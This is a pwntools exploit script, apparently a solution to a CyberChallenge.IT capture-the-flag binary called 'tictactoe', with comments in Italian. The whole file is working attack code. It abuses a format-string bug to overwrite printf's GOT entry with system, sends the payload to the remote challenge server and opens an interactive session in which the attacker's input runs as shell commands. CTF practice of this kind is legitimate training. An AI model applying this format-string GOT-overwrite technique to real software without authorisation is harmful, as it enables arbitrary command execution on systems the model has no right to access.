#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template tictactoe
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'tictactoe')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      No RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        No PIE (0x8048000)
# Stripped:   No


# Offset da usare per format string, in che posizione dello stack viene messo il mio input
offset_fs = 15

# Primo byte del canarino da sovrascrivere (non posso seguire questa strada perchè il mio input è tagliato a 128 byte)
# first_canary_byte = 129
# payload = b"A" * first_canary_byte

# payload = b"A"*8 + b" " + b"%p "*20


# Voglio modificare l'indirizzo della GOT, quindi prendo il suo indirizzo
printf_GOT = exe.got['printf']

# Voglio mettere al posto dell'indirizzo della GOT di printf l'eseguibile della system
system_SYM = exe.sym['system']

payload = fmtstr_payload(offset_fs, {printf_GOT:system_SYM})

# io = start()

io = remote("tictactoe.challs.cyberchallenge.it", 9132)

io.sendlineafter(b"Your move: ", payload)

io.interactive()

# A questo punto ho sostituito la printf con una "system" e quindi ogni mio input diverso da un numero viene interpretato come comando


# Posso fare questo exploit perhcè la GOT non è read-only in quanto non ci sta RELRO